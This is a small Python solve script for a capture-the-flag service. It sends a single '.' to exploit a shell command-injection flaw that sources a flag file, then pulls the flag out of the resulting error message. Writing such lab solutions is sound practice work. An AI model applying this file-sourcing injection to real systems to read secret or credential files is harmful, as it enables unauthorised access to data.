import re
import sys

# Server: input()[:1] is prepended to " /app/flag.txt" and run via os.system.
# Sending "." makes sh run `. /app/flag.txt`, which tries to execute the flag's
# first line as a command; sh prints "<file>: Alpaca{...}: not found" to stderr,
# which the service sends back to the client.

FLAG_RE = re.compile(rb"Alpaca\{\w+\}")


def main():
    # Send the one-character payload right away; the "> " prompt has no newline.
    sys.stdout.buffer.write(b".\n")
    sys.stdout.buffer.flush()
    data = b""
    while True:
        chunk = sys.stdin.buffer.read1(4096)
        if not chunk:
            break
        data += chunk
    m = FLAG_RE.search(data)
    if m:
        sys.stderr.write(m.group(0).decode() + "\n")
    else:
        sys.stderr.write("flag not found; raw output follows\n")
        sys.stderr.write(data.decode("utf-8", "replace") + "\n")


if __name__ == "__main__":
    main()
